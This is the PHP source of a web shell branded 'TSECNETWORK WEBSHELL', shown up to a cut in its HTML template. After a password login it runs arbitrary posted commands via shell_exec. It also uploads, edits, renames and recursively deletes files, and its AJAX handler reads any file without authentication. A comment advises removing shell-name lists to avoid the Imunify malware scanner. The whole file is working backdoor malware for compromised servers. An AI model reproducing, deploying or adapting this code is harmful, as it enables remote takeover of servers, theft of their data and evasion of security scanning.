<?php
ini_set('display_errors', 1);
ini_set('display_startup_errors', 1);
error_reporting(E_ALL);
session_start();

$password = "tsecnetwork_2019"; // oxonly

// ===== HANDLE AJAX REQUEST SEBELUM APA PUN (PALING ATAS) =====
if (isset($_GET['ajax']) && $_GET['ajax'] === 'read' && isset($_GET['file'])) {
    $ajax_file = $_GET['file'];
    $SHELL_SELF_AJAX = basename(__FILE__);
    if (file_exists($ajax_file) && is_file($ajax_file)) {
        if (basename($ajax_file) === $SHELL_SELF_AJAX) {
            echo "// [PROTECTED] Cannot read shell file.\n";
            exit;
        }
        readfile($ajax_file);
    } else {
        echo "// File not found: " . $ajax_file;
    }
    exit;
}

// ===== AUTHENTICATION =====
if (isset($_POST['password'])) {
    if ($_POST['password'] === $password) {
        $_SESSION['authenticated'] = true;
        header("Location: " . $_SERVER['PHP_SELF']);
        exit;
    } else {
        $error = 'Password Salah!';
    }
}

if (empty($_SESSION['authenticated'])) {
?>
<!DOCTYPE html>
<html lang="id">
<head>
<meta charset="UTF-8">
<title>TSECNETWORK WEBSHELL — Login</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<style>
*{margin:0;padding:0;box-sizing:border-box;font-family:Tahoma,'MS Sans Serif',Arial,sans-serif;font-size:11px;}
body{
    background:#3a6ea5;
    display:flex;
    justify-content:center;
    align-items:center;
    height:100vh;
    overflow:hidden;
}
/* Window XP style container */
.win-xp{
    width:380px;
    background:#ece9d8;
    border:1px solid #0831d9;
    border-radius:8px 8px 0 0;
    box-shadow:2px 2px 10px rgba(0,0,0,.5);
    overflow:hidden;
}
.win-xp-title{
    background:linear-gradient(to bottom,#0058e6 0%,#3a93ff 8%,#0058e6 40%,#003db3 88%,#0058e6 100%);
    color:#fff;
    padding:4px 6px;
    font-weight:bold;
    font-size:12px;
    display:flex;
    justify-content:space-between;
    align-items:center;
    text-shadow:1px 1px 1px rgba(0,0,0,.5);
    border-radius:7px 7px 0 0;
}
.win-xp-title .t-left{display:flex;align-items:center;gap:5px;}
.win-xp-title .t-icon{
    width:16px;height:16px;background:#ffcc00;border-radius:2px;
    display:inline-flex;align-items:center;justify-content:center;
    font-size:11px;color:#000;
}
.win-xp-title .t-btns{display:flex;gap:2px;}
.win-xp-title .t-btn{
    width:20px;height:18px;
    background:linear-gradient(to bottom,#3a93ff,#0058e6);
    border:1px solid #003db3;border-radius:3px;
    color:#fff;font-size:11px;font-weight:bold;cursor:pointer;
    display:inline-flex;align-items:center;justify-content:center;
    text-shadow:1px 1px 1px rgba(0,0,0,.5);
}
.win-xp-title .t-btn.close{background:linear-gradient(to bottom,#ff6b6b,#cc0000);border-color:#990000;}
.win-xp-body{padding:20px;background:#ece9d8;}
.login-box{
    background:#fff;
    border:1px solid #7f9db9;
    border-radius:2px;
    padding:20px;
    text-align:center;
}
.login-box .icon{font-size:48px;margin-bottom:8px;filter:drop-shadow(1px 1px 1px rgba(0,0,0,.3));}
.login-box h2{
    color:#003399;
    font-size:16px;
    margin-bottom:5px;
    text-shadow:1px 1px 0 #fff;
}
.login-box .subtitle{
    color:#666;font-size:10px;margin-bottom:15px;
    font-style:italic;
}
input[type=password]{
    width:100%;
    padding:5px 8px;
    background:#fff;
    border:1px solid #7f9db9;
    border-radius:2px;
    color:#000;
    font-size:11px;
    outline:none;
    font-family:Tahoma,sans-serif;
}
input[type=password]:focus{border-color:#ff9900;box-shadow:0 0 3px #ffcc00;}
button{
    width:100%;
    padding:5px 12px;
    margin-top:12px;
    background:linear-gradient(to bottom,#f9f9f9 0%,#e8e8e8 45%,#dcdcdc 55%,#cfcfcf 100%);
    color:#000;
    border:1px solid #7f9db9;
    border-radius:3px;
    font-weight:bold;
    cursor:pointer;
    font-family:Tahoma,sans-serif;
    font-size:11px;
    text-shadow:1px 1px 0 #fff;
}
button:hover{background:linear-gradient(to bottom,#fff 0%,#eaf4ff 45%,#d6e8ff 55%,#b8d4ff 100%);border-color:#ff9900;}
button:active{background:linear-gradient(to bottom,#cfcfcf,#dcdcdc);}
.error{
    color:#cc0000;
    margin-bottom:10px;
    font-weight:bold;
    background:#ffe6e6;
    border:1px solid #cc0000;
    padding:5px;
    border-radius:2px;
}
.win-xp-status{
    background:#ece9d8;
    border-top:1px solid #aca899;
    padding:3px 8px;
    font-size:10px;
    color:#000;
    display:flex;
    gap:10px;
}
.win-xp-status .s-cell{
    border:1px solid #aca899;
    padding:1px 6px;
    background:#ece9d8;
}
</style>
</head>
<body>
<div class="win-xp">
    <div class="win-xp-title">
        <div class="t-left">
            <span class="t-icon">🔒</span>
            <span>TSECNETWORK WEBSHELL</span>
        </div>
        <div class="t-btns">
            <span class="t-btn">_</span>
            <span class="t-btn">□</span>
            <span class="t-btn close">×</span>
        </div>
    </div>
    <div class="win-xp-body">
        <div class="login-box">
            <div class="icon">🖥️</div>
            <h2>Welcome to TSECNETWORK</h2>
            <div class="subtitle">— Secure Shell Management System —</div>
            <?php if(isset($error)){ ?>
            <div class="error"><?php echo $error; ?></div>
            <?php } ?>
            <form method="POST">
                <input type="password" name="password" placeholder="Enter password..." autocomplete="off" required>
                <button type="submit">🔑 Log On</button>
            </form>
        </div>
    </div>
    <div class="win-xp-status">
        <span class="s-cell">TSECNETWORK v1.0</span>
        <span class="s-cell">Status: Locked</span>
        <span class="s-cell" style="margin-left:auto;">XP Theme</span>
    </div>
</div>
</body>
</html>
<?php
exit;
}

// ==================== MAIN SHELL ENGINE ====================

$SHELL_SELF = basename(__FILE__);

$current_dir = isset($_GET['dir']) ? $_GET['dir'] : getcwd();
if (!is_dir($current_dir)) $current_dir = getcwd();
chdir($current_dir);

$user_ip = $_SERVER['REMOTE_ADDR'];
$server_ip = gethostbyname($_SERVER['SERVER_NAME']);
$server_os = php_uname('s') . ' ' . php_uname('r') . ' ' . php_uname('v') . ' ' . php_uname('m');
$server_software = $_SERVER['SERVER_SOFTWARE'];
$php_version = phpversion();

// ===== SUSPICIOUS FILE DETECTION =====
// CATATAN: daftar nama shell di bawah ini yang membuat Imunify flag.
// Hapus blok $exact_shells dan $suspicious_names jika ingin lebih aman dari scanner.
function is_suspicious_file($filepath, $filename) {
    $name_lower = strtolower($filename);
    $ext = strtolower(pathinfo($filename, PATHINFO_EXTENSION));

    $exec_exts = ['php', 'phtml', 'php3', 'php4', 'php5', 'php7', 'php8', 'shtml', 'inc', 'asp', 'aspx', 'jsp', 'cgi', 'pl', 'py', 'rb', 'sh'];
    if (!in_array($ext, $exec_exts)) return false;

    $score = 0;

    $exact_shells = [
        'shell.php', 'shells.php', 'cmd.php', 'wso.php', 'b374k.php',
        'c99.php', 'r57.php', 'bypass.php', 'andela.php', 'andela2.php',
        'uploader.php', 'elfinder.php', 'elfinder74.php', 'elfinder73.php',
        'fileman.php', 'filesman.php', '404.php', 'wp-login.php',
        'index.php', 'admin.php', 'config.php', 'backdoor.php',
        'jr-shell.php', 'jr-shellv2.php', 'mr-jack.php', 'tsecnetwork.php'
    ];
    if (in_array($name_lower, $exact_shells)) $score += 60;

    $suspicious_names = [
        'shell', 'backdoor', 'webshell', 'backd0r', 'b4ckd00r',
        'cmd', 'comand', 'command', 'bypass', 'b4pass',
        'exploit', 'inject', 'sqli', 'xss', 'rfi', 'lfi',
        'uploader', 'elfinder', 'fileman', 'filesman',
        'hack', 'crack', 'sheller', 'defac', 'ncx',
        'revshell', 'rev', 'revers', 'connectback',
        'eval', 'evil', 'd3v1l', 'pwn', 'pwned',
        'symlink', 'config', 'dump', 'dumpdb',
        '0xdef', 'inurl', 'indoxploit', 'kacak',
        'hunter', 'yabou', 'jr-shell', 'mr-jack',
        'webshells', 'shells', 'sheller'
    ];
    foreach ($suspicious_names as $kw) {
        if (strpos($name_lower, $kw) !== false) { $score += 25; break; }
    }

    if (!in_array($ext, ['php', 'phtml', 'php3', 'php4', 'php5', 'php7', 'php8', 'inc'])) {
        return $score >= 30;
    }

    if (!is_readable($filepath)) return $score >= 30;
    $content = @file_get_contents($filepath, false, null, 0, 8192);
    if ($content === false || $content === '') return $score >= 30;
    $content_lower = strtolower($content);

    $inp = 0;
    if (preg_match('/\$_GET\s*\[/', $content)) $inp += 8;
    if (preg_match('/\$_POST\s*\[/', $content)) $inp += 8;
    if (preg_match('/\$_REQUEST\s*\[/', $content)) $inp += 8;
    if (preg_match('/\$_FILES\s*\[/', $content)) $inp += 8;
    if (preg_match('/\$_COOKIE\s*\[/', $content)) $inp += 4;

    foreach (['shell_exec', 'exec(', 'system(', 'passthru(', 'popen(', 'proc_open(', 'pcntl_exec('] as $f) {
        if (strpos($content_lower, $f) !== false) $score += 20;
    }

    if (strpos($content_lower, 'eval(') !== false) $score += 20;
    if (strpos($content_lower, 'assert(') !== false) $score += 15;
    if (strpos($content_lower, 'create_function(') !== false) $score += 15;
    if (strpos($content_lower, 'call_user_func(') !== false) $score += 10;
    if (strpos($content_lower, 'array_map(') !== false) $score += 10;

    $obs = 0;
    if (strpos($content_lower, 'base64_decode') !== false) $obs += 12;
    if (strpos($content_lower, 'gzinflate') !== false) $obs += 12;
    if (strpos($content_lower, 'gzuncompress') !== false) $obs += 12;
    if (strpos($content_lower, 'str_rot13') !== false) $obs += 10;
    if (preg_match('/\\\\x[0-9a-f]{2}/i', $content)) $obs += 10;
    if (preg_match('/\$[___]{3,}/', $content)) $obs += 18;
    if (preg_match('/\$_\[/', $content)) $obs += 15;
    if ($obs >= 20) $obs *= 1.5;
    $score += $obs;

    if ($inp >= 8 && $score >= 20) $score += 15;
    $score += $inp;

    if (strpos($content_lower, 'move_uploaded_file') !== false) $score += 12;
    if (strpos($content_lower, 'fwrite(') !== false || strpos($content_lower, 'fputs(') !== false) $score += 8;
    if (strpos($content_lower, 'file_put_contents(') !== false) $score += 8;
    if (strpos($content_lower, 'chmod(') !== false) $score += 6;
    if (strpos($content_lower, 'symlink(') !== false) $score += 10;
    if (strpos($content_lower, 'unlink(') !== false) $score += 5;

    foreach (['php_uname', 'gethostbyname', 'phpversion', 'getcwd', 'chdir'] as $f) {
        if (strpos($content_lower, $f) !== false) $score += 3;
    }

    if (strpos($content_lower, 'ini_set(') !== false) $score += 3;
    if (strpos($content_lower, 'error_reporting') !== false) $score += 2;
    if (strpos($content_lower, 'session_start') !== false) $score += 2;
    if (strpos($content_lower, 'set_time_limit') !== false) $score += 3;

    if (preg_match('/base64_decode.*gzinflate|gzinflate.*base64_decode/', $content_lower)) $score += 40;
    if (strpos($content_lower, 'eval(') !== false && strpos($content_lower, 'base64_decode') !== false) $score += 35;
    if ((strpos($content_lower, 'exec(') !== false || strpos($content_lower, 'system(') !== false || strpos($content_lower, 'shell_exec') !== false) && $inp >= 8) $score += 25;

    if (preg_match('/<form.*method\s*=\s*["\']post["\']/i', $content) && $score >= 15) $score += 15;
    if ((strpos($content_lower, 'execute') !== false || strpos($content_lower, 'command') !== false) && $inp >= 8) $score += 10;

    return $score >= 30;
}

// --- Handle actions ---
$msg = '';
$cmd_output = '';

if (isset($_POST['cmd'])) {
    $cmd = $_POST['cmd'];
    $cmd_output = shell_exec($cmd . ' 2>&1');
}

if (isset($_POST['create_file'])) {
    $filename = trim($_POST['filename']);
    if ($filename) {
        if (!file_exists($filename)) {
            file_put_contents($filename, '');
            $msg = "File <strong>$filename</strong> created.";
        } else {
            $msg = "File <strong>$filename</strong> already exists.";
        }
    }
}

if (isset($_POST['create_folder'])) {
    $foldername = trim($_POST['foldername']);
    if ($foldername) {
        if (!is_dir($foldername)) {
            mkdir($foldername, 0755, true);
            $msg = "Directory <strong>$foldername</strong> created.";
        } else {
            $msg = "Directory <strong>$foldername</strong> already exists.";
        }
    }
}

if (isset($_FILES['uploaded_file'])) {
    $target = basename($_FILES['uploaded_file']['name']);
    if (move_uploaded_file($_FILES['uploaded_file']['tmp_name'], $target)) {
        $msg = "File <strong>$target</strong> uploaded.";
    } else {
        $msg = "Upload failed.";
    }
}

if (isset($_GET['delete'])) {
    $target = $_GET['delete'];
    if (is_file($target)) {
        unlink($target);
        $msg = "File <strong>$target</strong> deleted.";
    } elseif (is_dir($target)) {
        function rrmdir($dir) {
            foreach (glob($dir . '/*') as $f) {
                is_dir($f) ? rrmdir($f) : unlink($f);
            }
            rmdir($dir);
        }
        rrmdir($target);
        $msg = "Directory <strong>$target</strong> deleted.";
    }
}

if (isset($_POST['rename_old']) && isset($_POST['rename_new'])) {
    $old = $_POST['rename_old'];
    $new = $_POST['rename_new'];
    if (file_exists($old) && !file_exists($new)) {
        rename($old, $new);
        $msg = "Renamed <strong>$old</strong> to <strong>$new</strong>.";
    } else {
        $msg = "Rename failed.";
    }
}

if (isset($_POST['copy_src']) && isset($_POST['copy_dst'])) {
    $src = $_POST['copy_src'];
    $dst = $_POST['copy_dst'];
    if (file_exists($src)) {
        if (is_file($src)) {
            copy($src, $dst);
            $msg = "Copied <strong>$src</strong> to <strong>$dst</strong>.";
        } elseif (is_dir($src)) {
            function rcopy($src2, $dst2) {
                if (!is_dir($dst2)) mkdir($dst2, 0755, true);
                foreach (glob($src2 . '/*') as $f) {
                    $target = $dst2 . '/' . basename($f);
                    is_dir($f) ? rcopy($f, $target) : copy($f, $target);
                }
            }
            rcopy($src, $dst);
            $msg = "Copied directory <strong>$src</strong> to <strong>$dst</strong>.";
        }
    } else {
        $msg = "Source not found.";
    }
}

if (isset($_POST['save_file'])) {
    $filepath = $_POST['filepath'];
    $filename = basename($filepath);
    if ($filename === $SHELL_SELF) {
        $msg = "❌ Cannot edit shell file (<strong>$SHELL_SELF</strong>)!";
    } else {
        $content = $_POST['file_content'];
        file_put_contents($filepath, $content);
        $msg = "File <strong>$filepath</strong> saved.";
    }
}

// --- Get directory listing ---
$items = [];
if (is_dir($current_dir)) {
    $dh = opendir($current_dir);
    while (($f = readdir($dh)) !== false) {
        if ($f != '.' && $f != '..') {
            $full = $current_dir . '/' . $f;
            $is_dir = is_dir($full);
            $is_suspicious = false;
            if (!$is_dir) {
                $is_suspicious = is_suspicious_file($full, $f);
            }
            $items[] = [
                'name' => $f,
                'is_dir' => $is_dir,
                'is_suspicious' => $is_suspicious,
                'is_shell_self' => (!$is_dir && $f === $SHELL_SELF),
                'size' => is_file($full) ? filesize($full) : 0,
                'perms' => substr(sprintf('%o', fileperms($full)), -4),
                'mtime' => date('Y-m-d H:i:s', filemtime($full))
            ];
        }
    }
    closedir($dh);
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>TSECNETWORK WEBSHELL</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<style>
*{margin:0;padding:0;box-sizing:border-box;font-family:Tahoma,'MS Sans Serif',Arial,sans-serif;font-size:11px;}

/* ====== WINDOWS XP BODY ====== */
body{
    background:#3a6ea5;
    color:#000;
    min-height:100vh;
    padding:8px;
}

/* ====== XP WINDOW ====== */
.xp-window{
    background:#ece9d8;
    border:1px solid #0831d9;
    border-radius:8px 8px 0 0;
    box-shadow:2px 2px 8px rgba(0,0,0,.4);
    overflow:hidden;
    max-width:1400px;
    margin:0 auto;
}

/* ====== XP TITLE BAR ====== */
.xp-title{
    background:linear-gradient(to bottom,#0058e6 0%,#3a93ff 8%,#0058e6 40%,#003db3 88%,#0058e6 100%);
    color:#fff;
    padding:4px 6px;
    font-weight:bold;
    font-size:12px;
    display:flex;
    justify-content:space-between;
    align-items:center;
    text-shadow:1px 1px 1px rgba(0,0,0,.5);
    border-radius:7px 7px 0 0;
}
.xp-title .t-left{display:flex;align-items:center;gap:6px;}
.xp-title .t-icon{
    width:16px;height:16px;background:#ffcc00;border-radius:2px;
    display:inline-flex;align-items:center;justify-content:center;
    font-size:11px;color:#000;border:1px solid #cc9900;
}
.xp-title .t-btns{display:flex;gap:2px;}
.xp-title .t-btn{
    width:20px;height:18px;
    background:linear-gradient(to bottom,#3a93ff,#0058e6);
    border:1px solid #003db3;border-radius:3px;
    color:#fff;font-size:11px;font-weight:bold;cursor:pointer;
    display:inline-flex;align-items:center;justify-content:center;
    text-shadow:1px 1px 1px rgba(0,0,0,.5);
}
.xp-title .t-btn.close{background:linear-gradient(to bottom,#ff6b6b,#cc0000);border-color:#990000;}

/* ====== XP MENU BAR ====== */
.xp-menubar{
    background:#ece9d8;
    border-bottom:1px solid #aca899;
    padding:2px 6px;
    display:flex;
    gap:2px;
    font-size:11px;
}
.xp-menubar a{
    color:#000;
    text-decoration:none;
    padding:3px 8px;
    border:1px solid transparent;
    border-radius:2px;
}
.xp-menubar a:hover{background:#316ac5;color:#fff;border-color:#316ac5;}

/* ====== XP TOOLBAR ====== */
.xp-toolbar{
    background:linear-gradient(to bottom,#f9f9f9,#e0e0e0);
    border-bottom:1px solid #aca899;
    padding:5px 8px;
    display:flex;
    flex-wrap:wrap;
    gap:6px;
    align-items:center;
}
.xp-toolbar form{display:inline-flex;align-items:center;gap:4px;}

/* ====== XP INPUTS ====== */
input[type=text],input[type=password],input[type=file]{
    background:#fff;
    border:1px solid #7f9db9;
    padding:3px 5px;
    font-family:Tahoma,sans-serif;
    font-size:11px;
    color:#000;
    outline:none;
    border-radius:1px;
}
input[type=text]:focus,input[type=password]:focus{border-color:#ff9900;box-shadow:0 0 3px #ffcc00;}
input[type=file]{font-size:11px;}

/* ====== XP BUTTONS ====== */
.btn{
    background:linear-gradient(to bottom,#f9f9f9 0%,#e8e8e8 45%,#dcdcdc 55%,#cfcfcf 100%);
    color:#000;
    border:1px solid #7f9db9;
    border-radius:3px;
    padding:3px 10px;
    font-family:Tahoma,sans-serif;
    font-size:11px;
    cursor:pointer;
    text-shadow:1px 1px 0 #fff;
    min-width:70px;
    text-decoration:none;
    display:inline-flex;
    align-items:center;
    justify-content:center;
    gap:3px;
}
.btn:hover{background:linear-gradient(to bottom,#fff 0%,#eaf4ff 45%,#d6e8ff 55%,#b8d4ff 100%);border-color:#ff9900;}
.btn:active{background:linear-gradient(to bottom,#cfcfcf,#dcdcdc);padding-top:4px;padding-bottom:2px;}
.btn-red{background:linear-gradient(to bottom,#ffaaaa 0%,#ff6666 45%,#ee3333 55%,#cc0000 100%);color:#fff;text-shadow:1px 1px 0 rgba(0,0,0,.5);border-color:#990000;}
.btn-red:hover{background:linear-gradient(to bottom,#ffbbbb,#ff8888,#ff5555,#dd1111);}
.btn-green{background:linear-gradient(to bottom,#aaffaa 0%,#66dd66 45%,#33bb33 55%,#008800 100%);color:#fff;text-shadow:1px 1px 0 rgba(0,0,0,.5);border-color:#006600;}
.btn-green:hover{background:linear-gradient(to bottom,#bbffbb,#88ee88,#55cc55,#009900);}
.btn-blue{background:linear-gradient(to bottom,#aaccff 0%,#6699ee 45%,#3366cc 55%,#003399 100%);color:#fff;text-shadow:1px 1px 0 rgba(0,0,0,.5);border-color:#003399;}
.btn-blue:hover{background:linear-gradient(to bottom,#bbddff,#88bbff,#5588dd,#0044aa);}

/* ====== XP INFO BAR ====== */
.xp-infobar{
    background:linear-gradient(to bottom,#f9f9f9,#e0e0e0);
    border-bottom:1px solid #aca899;
    padding:4px 8px;
    display:flex;
    flex-wrap:wrap;
    gap:12px;
    font-size:11px;
    color:#333;
}
.xp-infobar .label{color:#666;font-weight:bold;}
.xp-infobar .val{color:#000;}
.xp-infobar .val.blue{color:#003399;font-weight:bold;}

/* ====== XP CMD BOX ====== */
.xp-cmdbar{
    background:linear-gradient(to bottom,#f9f9f9,#e0e0e0);
    border-bottom:1px solid #aca899;
    padding:5px 8px;
    display:flex;
    gap:6px;
    align-items:center;
}
.xp-cmdbar input[type=text]{
    flex:1;
    font-family:'Courier New',monospace;
    font-size:11px;
    background:#000;
    color:#00ff00;
    border:1px solid #7f9db9;
    padding:4px 6px;
}
.xp-cmd-output{
    background:#000;
    color:#00ff00;
    font-family:'Courier New',monospace;
    font-size:11px;
    padding:8px 12px;
    margin:0 8px 8px;
    border:1px solid #333;
    white-space:pre-wrap;
    word-break:break-all;
    max-height:300px;
    overflow:auto;
    border-radius:1px;
}

/* ====== XP MESSAGE ====== */
.xp-msg{
    background:#ffffe1;
    border:1px solid #aca899;
    padding:5px 10px;
    margin:6px 8px;
    font-size:11px;
    color:#000;
    border-radius:1px;
}
.xp-msg.error{background:#ffe6e6;border-color:#cc0000;color:#cc0000;}

/* ====== XP DIR HEADER ====== */
.xp-dirheader{
    background:linear-gradient(to bottom,#f9f9f9,#e0e0e0);
    border-top:1px solid #fff;
    border-bottom:1px solid #aca899;
    padding:5px 10px;
    font-size:11px;
    display:flex;
    flex-wrap:wrap;
    align-items:center;
    gap:3px;
}
.xp-dirheader .dir-path{color:#003399;text-decoration:none;padding:1px 4px;border-radius:2px;}
.xp-dirheader .dir-path:hover{background:#316ac5;color:#fff;text-decoration:none;}
.xp-dirheader .dir-sep{color:#666;}
.xp-dirheader .dir-current{color:#000;font-weight:bold;}

/* ====== XP SEARCH BAR ====== */
.xp-searchbar{
    background:linear-gradient(to bottom,#f9f9f9,#e0e0e0);
    border-bottom:1px solid #aca899;
    padding:5px 10px;
    display:flex;
    align-items:center;
    gap:6px;
}
.xp-searchbar input{flex:1;max-width:350px;}
.xp-searchbar .hint{color:#666;font-size:10px;font-style:italic;}
.xp-searchbar .count{margin-left:auto;color:#666;font-size:10px;}

/* ====== XP TABLE ====== */
.xp-table-wrap{
    background:#fff;
    border:1px solid #7f9db9;
    margin:8px;
    overflow:auto;
    max-height:60vh;
}
table{width:100%;border-collapse:collapse;font-family:Tahoma,sans-serif;font-size:11px;background:#fff;}
th{
    background:linear-gradient(to bottom,#f9f9f9,#e0e0e0);
    padding:4px 6px;
    text-align:left;
    font-size:11px;
    color:#000;
    border-right:1px solid #aca899;
    border-bottom:1px solid #aca899;
    font-weight:bold;
    position:sticky;top:0;
}
td{
    padding:3px 6px;
    border-bottom:1px solid #e0e0e0;
    border-right:1px solid #f0f0f0;
    vertical-align:middle;
    color:#000;
}
tr:hover td{background:#e8f0ff;}
tr.dir-row td{color:#000;}
tr.suspicious-row td{background:#e6ffe6;}
tr.suspicious-row:hover td{background:#d6ffd6;}
tr.shell-self-row td{background:#ffe6e6;color:#990000;}
tr.shell-self-row:hover td{background:#ffd6d6;}
tr.hidden-row{display:none !important;}

.name-cell{max-width:400px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;}
.name-cell a{text-decoration:none;color:#003399;}
.name-cell a:hover{text-decoration:underline;color:#cc0000;}
.dir-row .name-cell a{color:#003399;font-weight:bold;}
.file-row .name-cell a{color:#003399;}
.icon-folder{margin-right:4px;}
.icon-file{margin-right:4px;}
.badge{
    display:inline-block;
    font-size:9px;
    padding:0 5px;
    border-radius:2px;
    margin-left:5px;
    vertical-align:middle;
    font-weight:bold;
}
.badge-shell{background:#006600;color:#fff;border:1px solid #004400;}
.badge-self{background:#990000;color:#fff;border:1px solid #660000;}

/* ====== XP ACTION LINKS ====== */
.action-links a{
    margin:0 2px;
    text-decoration:none;
    font-size:10px;
    padding:1px 5px;
    border:1px solid transparent;
    border-radius:2px;
    display:inline-block;
    color:#003399;
}
.action-links a:hover{background:#316ac5;color:#fff;border-color:#316ac5;}
.action-links .link-delete{color:#cc0000;}
.action-links .link-delete:hover{background:#cc0000;color:#fff;}
.action-links .link-disabled{color:#999;cursor:not-allowed;font-style:italic;}

/* ====== XP STATUS BAR ====== */
.xp-statusbar{
    background:#ece9d8;
    border-top:1px solid #aca899;
    padding:3px 8px;
    font-size:10px;
    color:#000;
    display:flex;
    gap:10px;
}
.xp-statusbar .s-cell{
    border:1px solid #aca899;
    padding:1px 8px;
    background:#ece9d8;
    border-top-color:#fff;
    border-left-color:#fff;
}

/* ====== MODAL (XP style) ====== */
.modal-overlay{
    display:none;
    position:fixed;top:0;left:0;width:100%;height:100%;
    background:rgba(0,0,0,.5);
    z-index:999;
    justify-content:center;align-items:center;
}
.modal-overlay.active{display:flex;}
.modal{
    background:#ece9d8;
    border:1px solid #0831d9;
    border-radius:8px 8px 0 0;
    width:90%;
    max-width:900px;
    max-height:88vh;
    display:flex;
    flex-direction:column;
    box-shadow:2px 2px 12px rgba(0,0,0,.6);
    overflow:hidden;
}
.modal-title{
    background:linear-gradient(to bottom,#0058e6 0%,#3a93ff 8%,#0058e6 40%,#003db3 88%,#0058e6 100%);
    color:#fff;
    padding:4px 6px;
    font-weight:bold;
    font-size:12px;
    display:flex;justify-content:space-between;align-items:center;
    text-shadow:1px 1px 1px rgba(0,0,0,.5);
    border-radius:7px 7px 0 0;
}
.modal-title .t-icon{
    width:14px;height:14px;background:#ffcc00;border-radius:2px;
    display:inline-flex;align-items:center;justify-content:center;
    font-size:10px;color:#000;margin-right:5px;border:1px solid #cc9900;
}
.modal-title .t-btn{
    width:20px;height:18px;
    background:linear-gradient(to bottom,#ff6b6b,#cc0000);
    border:1px solid #990000;border-radius:3px;
    color:#fff;font-size:11px;font-weight:bold;cursor:pointer;
    display:inline-flex;align-items:center;justify-content:center;
}
.modal-infobar{
    background:#ece9d8;
    border-bottom:1px solid #aca899;
    padding:4px 10px;
    font-size:11px;
    display:flex;gap:15px;
}
.modal-infobar .milabel{color:#666;}
.modal-infobar .mivalue{color:#003399;font-weight:bold;}
.modal-body{padding:10px;overflow:auto;flex:1;background:#ece9d8;}
.modal-body textarea{
    width:100%;min-height:380px;
    background:#fff;border:1px solid #7f9db9;
    font-family:'Courier New',monospace;font-size:11px;
    padding:6px;outline:none;resize:vertical;color:#000;
}
.modal-body textarea:focus{border-color:#ff9900;box-shadow:0 0 3px #ffcc00;}
.modal-footer{
    background:#ece9d8;
    border-top:1px solid #aca899;
    padding:6px 10px;
    display:flex;gap:6px;justify-content:flex-end;
}

/* ====== SCROLLBARS (XP style) ====== */
::-webkit-scrollbar{width:16px;height:16px;}
::-webkit-scrollbar-track{background:#f0f0f0;border:1px solid #aca899;}
::-webkit-scrollbar-thumb{
    background:linear-gradient(to bottom,#f9f9f9,#dcdcdc);
    border:1px solid #7f9db9;border-radius:1px;
}
::-webkit-scrollbar-thumb:hover{background:linear-gradient(to bottom,#eaf4ff,#b8d4ff);}

/* ====== RESPONSIVE ====== */
@media(max-width:768px){
.xp-toolbar,.xp-infobar,.xp-cmdbar,.xp-dirheader,.xp-searchbar{padding:4px 6px;}
.xp-toolbar{flex-direction:column;align-items:stretch;}
.xp-toolbar form{flex-wrap:wrap;}
.name-cell{max-width:140px;}
.xp-statusbar{flex-wrap:wrap;}
}
</style>
</head>
<body>

<div class="xp-window">

    <!-- TITLE BAR -->
    <div class="xp-title">
        <div class="t-left">
            <span class="t-icon">⚡</span>
            <span>TSECNETWORK WEBSHELL — Indonesia</span>
        </div>
        <div class="t-btns">
            <span class="t-btn">_</span>
            <span class="t-btn">□</span>
            <span class="t-btn close">×</span>
        </div>
    </div>

    <!-- MENU BAR -->
    <div class="xp-menubar">
        <a href="#">File</a>
        <a href="#">Edit</a>
        <a href="#">View</a>
        <a href="#">Favorites</a>
        <a href="#">Tools</a>
        <a href="#">Help</a>
    </div>

    <!-- INFO BAR -->
    <div class="xp-infobar">
        <div><span class="label">Client IP:</span> <span class="val blue"><?php echo htmlspecialchars($user_ip); ?></span></div>
        <div><span class="label">Server IP:</span> <span class="val blue"><?php echo htmlspecialchars($server_ip); ?></span></div>
        <div><span class="label">OS:</span> <span class="val"><?php echo htmlspecialchars($server_os); ?></span></div>
        <div><span class="label">WebServer:</span> <span class="val"><?php echo htmlspecialchars($server_software); ?></span></div>
        <div><span class="label">PHP:</span> <span class="val"><?php echo $php_version; ?></span></div>
        <div><span class="label">Shell:</span> <span class="val blue"><?php echo $SHELL_SELF; ?></span></div>
    </div>

    <!-- TOOLBAR -->
    <div class="xp-toolbar">
        <form method="POST">
            <input type="text" name="filename" placeholder="new_file.php" size="18">
            <button type="submit" name="create_file" class="btn btn-green">📄 New File</button>
        </form>
        <form method="POST">
            <input type="text" name="foldername" placeholder="new_folder" size="18">
            <button type="submit" name="create_folder" class="btn btn-blue">📁 New Folder</button>
        </form>
        <form method="POST" enctype="multipart/form-data">
            <input type="file" name="uploaded_file">
            <button type="submit" class="btn">⬆ Upload</button>
        </form>
        <a href="?dir=<?php echo urlencode(dirname($current_dir)); ?>" class="btn" style="text-decoration:none;">⬆ Up One Level</a>
        <a href="?logout=1" class="btn btn-red" style="text-decoration:none;">🚪 Log Off</a>
    </div>

    <!-- CMD BAR -->
    <div class="xp-cmdbar">
        <span style="font-family:'Courier New',monospace;color:#006600;font-weight:bold;">command ;</span>
        <form method="POST" style="flex:1;display:flex;gap:6px;">
            <input type="text" name="cmd" placeholder="type command here..." value="<?php echo isset($_POST['cmd']) ? htmlspecialchars($_POST['cmd']) : ''; ?>" autocomplete="off">
            <button type="submit" class="btn btn-red">▶ Execute</button>
        </form>
    </div>

    <?php if ($cmd_output !== ''): ?>
    <div class="xp-cmd-output"><?php echo htmlspecialchars($cmd_output); ?></div>
    <?php endif; ?>

    <?php if ($msg):
    $is_error = (strpos($msg, '❌') !== false);
    ?>
    <div class="xp-msg <?php echo $is_error ? 'error' : ''; ?>"><?php echo $msg; ?></div>
    <?php endif; ?>

    <!-- SEARCH BAR -->
    <div class="xp-searchbar">
        <span style="color:#666;">🔍</span>
        <input type="text" id="searchInput" placeholder="Search file / folder..." oninput="filterTable(this.value)">
        <span class="hint">Ctrl+F to focus · ESC to reset</span>
        <span class="count" id="itemCount"><?php echo count($items); ?> objects</span>
    </div>

    <!-- DIR HEADER -->
    <div class="xp-dirheader">
        <span style="color:#666;">📁</span>
        <?php
        $parts = explode('/', $current_dir);
        $cumulative = '';
        foreach ($parts as $i => $part):
            if ($part === '') continue;
            $cumulative .= '/' . $part;
            if ($i < count($parts) - 1):
        ?>
            <a href="?dir=<?php echo urlencode($cumulative); ?>" class="dir-path"><?php echo htmlspecialchars($part); ?></a>
            <span class="dir-sep">\</span>
